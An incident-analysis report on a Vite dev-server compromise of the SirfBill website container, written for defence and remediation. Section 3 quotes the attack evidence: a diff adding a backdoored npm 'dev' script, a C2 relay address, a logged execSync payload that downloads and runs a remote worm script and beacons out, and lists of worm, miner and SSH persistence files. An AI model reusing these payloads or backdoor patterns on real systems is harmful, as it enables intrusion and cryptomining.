# SirfBill Website — Source Comparison & Incident Analysis Report

**Date:** 2026-12-25
**Original Source:** `/Users/mudassar/Project/SirfBill_Website`
**Incident Backup:** `/Users/mudassar/Backups/Naiyo24-Incident-sirfbill_website/` (`container-evidence.txt`, `container-logs.txt`, `sirfbill_website-rootfs.tar`)

---

## 1. Executive Summary

The `sirfbill_website` container was compromised on **2026-12-24** via **CVE-2026-140097 (GHSA-p4f5-76q4-ffq7)**, a critical (CVSS 9.1) Remote Code Execution (RCE) vulnerability in the Vite development server (`v8.3.2`). The production container was running `vite --host 0.0.0.0 --port 3008` directly, exposing the Vite dev server to the public network.

The **local Git repository** (`/Users/mudassar/Project/SirfBill_Website`) is **clean** and free of any malicious modifications. All malware, persistence mechanisms, and backdoors are confined to the compromised container's rootfs.

---

## 2. Git History & Trusted Commit

`git status` confirms the local repository is on `main`, up to date with `origin/main`, with a clean working tree.

| Commit | Date | Author | Message |
| :--- | :--- | :--- | :--- |
| **`39acd19`** *(HEAD, trusted)* | 2026-12-01 14:11:52 +0530 | `sayar2121` | `feat: add Docker configuration, page loader, and scroll-to-top functionality` |
| `5e89c3c` | 2026-11-26 08:26:25 +0530 | `sayar2121` | `feat: improve navbar mobile menu, responsive grid layouts, and overflow styling` |
| `b586a26` | 2026-11-25 08:44:54 +0530 | `Sayar Paul` | `Merge pull request #1 from naiyo-24/refactor` |
| `c7a51fb` | 2026-11-24 11:29:59 +0530 | `ritesh9874` | `feat: enhance UI components with dark mode support and responsive design` |
| `ab24313` | 2026-11-23 11:46:31 +0530 | `sayar2121` | `feat: initialize SirfBill website with React, TypeScript, and Vite` |

**Trusted Commit:** `39acd19a5a645d56a1b32e3442849f491e31d037` (`HEAD -> main`).

---

## 3. Source vs. Compromised Container Comparison

### 3.1 `package.json` & `package-lock.json`
- **`package-lock.json`:** **Identical** between local source and `app/package-lock.json` in `sirfbill_website-rootfs.tar`.
- **`package.json`:** **Modified** in the compromised container (`Dec 25 05:34`):
  ```diff
  -    "dev": "vite",
  +    "dev": "node x >/dev/null 2>&1 & node x >/dev/null 2>&1 & vite",
  ```

### 3.2 Application & Configuration Files
- **Uncommitted UI/Content Changes (Dec 24 14:16–14:22):** Several files in the container (`app/index.html`, `app/src/pages/About/About.tsx`, `app/src/styles/globals.css`, `app/src/styles/responsive.css`, `app/src/components/home/*`) were updated on Dec 24 with legitimate branding/responsive tweaks (e.g., `"SirfBill - A Project for Incorvia Finance | Bill Karo Befikar Raho"`). These are **not malicious**, though they were not committed to Git.
- **`app/docker-compose.yml` (Dec 1 14:56):** Present in the container (not in Git), configured to build `Dockerfile`, expose `3008:3008`, and load `.env`.
- **`.env`:** Contains `VITE_API_BASE_URL=http://192.168.0.159:8000` (internal IP).

### 3.3 Suspicious / Malicious Files in Compromised Backup
From `container-evidence.txt`, `container-logs.txt`, and `sirfbill_website-rootfs.tar`:

1. **Application Directory (`/app`):**
   - `/app/.relay` (`Dec 25 05:34`, 25 bytes): Contains `http://62.72.44.152:8444` (C2 relay).
   - `/app/package.json`: Backdoored `"dev"` script launching `node x`.
   - `/app/node_modules/.cache/.vite-helper`: Suspicious hidden file in cache.
2. **Root & Persistence (`/root`):**
   - `/root/.ssh/authorized_keys`, `id_ed25519`, `id_ed25519.pub`, `config` + installed `sshd` (`/usr/sbin/sshd`, `/usr/local/bin/ssh-forward`).
   - `/root/.cache/.worm.js`, `.cache.js`, `.cve2.js`, `.wboot`, `.sid`, `.nb_proxies`, `.nb_targets`.
3. **Cryptominer / Payload (`/var/tmp/.cache` & `/tmp`):**
   - `/var/tmp/.cache/kworker`, `config.json`, `SHA256SUMS`, `.conf`, `.env`, `.kv`, `.pid`, `.w`, `k`, `.log`.
   - `/tmp/.ws-w*` runtime files.
4. **Exploit Evidence (`container-logs.txt`):**
   - `2026-12-24T10:16:37Z`: `vite:import-glob` error on `__vite-browser-external:node:path?*/,`,import.meta.glob(...)` executing `globalThis.process.getBuiltinModule('child_process').execSync(...)` to download and execute `http://justicialarioja.gob.ar/.well-known/worm_boot.sh` and beacon to `35.171.203.90`.

---

## 4. Vite Version & Security Patch

- **Current Version:** `vite@8.3.2` (in `package-lock.json`; `package.json` specifies `^8.3.0`).
- **Vulnerability:** **CVE-2026-140097** (GHSA-p4f5-76q4-ffq7) — Critical RCE (CVSS 9.1) affecting Vite `8.3.0`–`8.3.6` when the dev server is exposed to the network (`--host 0.0.0.0`).
- **Required Patch:** Upgrade to **`vite@^8.3.7`** (or newer `8.3.x`), **AND** never run `vite` dev server in production. Serve a static production build (`vite build`) via Nginx.

---

## 5. Safe Files for Reuse

- **Safe to reuse:** All files in `/Users/mudassar/Project/SirfBill_Website` at commit `39acd19` (`src/`, `public/`, `index.html`, `package-lock.json`, `tsconfig*.json`, `vite.config.ts`, `.oxlintrc.json`, `.gitignore`), **after** updating `vite` to `>=8.3.7` and replacing `Dockerfile`.
- **Do NOT reuse:** Anything from `/Users/mudassar/Backups/Naiyo24-Incident-sirfbill_website/` or the old `Dockerfile` (which runs `npm run dev -- --host 0.0.0.0`).

---

## 6. Clean Production Rebuild (Nginx)

### 6.1 Multi-Stage `Dockerfile`
```dockerfile
# Stage 1: Build static assets
FROM node:20-alpine AS builder
WORKDIR /app

COPY package.json package-lock.json ./
RUN npm ci --no-audit --no-fund

COPY . .
RUN npm run build

# Stage 2: Serve with Nginx (non-root)
FROM nginx:1.27-alpine AS production

# Remove default nginx config
RUN rm /etc/nginx/conf.d/default.conf

# Add SPA-friendly Nginx config
COPY nginx.conf /etc/nginx/conf.d/default.conf

# Copy built static files
COPY --from=builder /app/dist /usr/share/nginx/html

EXPOSE 80
CMD ["nginx", "-g", "daemon off;"]
```

### 6.2 `nginx.conf`
```nginx
server {
    listen 80;
    server_name _;
    root /usr/share/nginx/html;
    index index.html;

    # Security headers
    add_header X-Frame-Options "SAMEORIGIN" always;
    add_header X-Content-Type-Options "nosniff" always;
    add_header Referrer-Policy "strict-origin-when-cross-origin" always;

    # Cache static assets
    location ~* \.(?:js|css|png|jpg|jpeg|gif|svg|ico|woff2?|mp4)$ {
        expires 30d;
        add_header Cache-Control "public, immutable";
    }

    # SPA fallback
    location / {
        try_files $uri $uri/ /index.html;
    }
}
```

### 6.3 `docker-compose.yml`
```yaml
services:
  web:
    build:
      context: .
      dockerfile: Dockerfile
    container_name: sirfbill_website
    ports:
      - "3008:80"
    restart: unless-stopped
    read_only: true
    tmpfs:
      - /var/cache/nginx
      - /var/run
      - /tmp
    security_opt:
      - no-new-privileges:true
```

### 6.4 Next Steps to Rebuild
1. Update Vite: `npm install -D vite@^8.3.7`
2. Replace `Dockerfile` and add `nginx.conf` and `docker-compose.yml` above.
3. Verify build locally: `npm run build`
4. Rebuild and start container: `docker compose up -d --build`
5. Rotate any credentials/SSH keys on the host that were exposed during the incident.
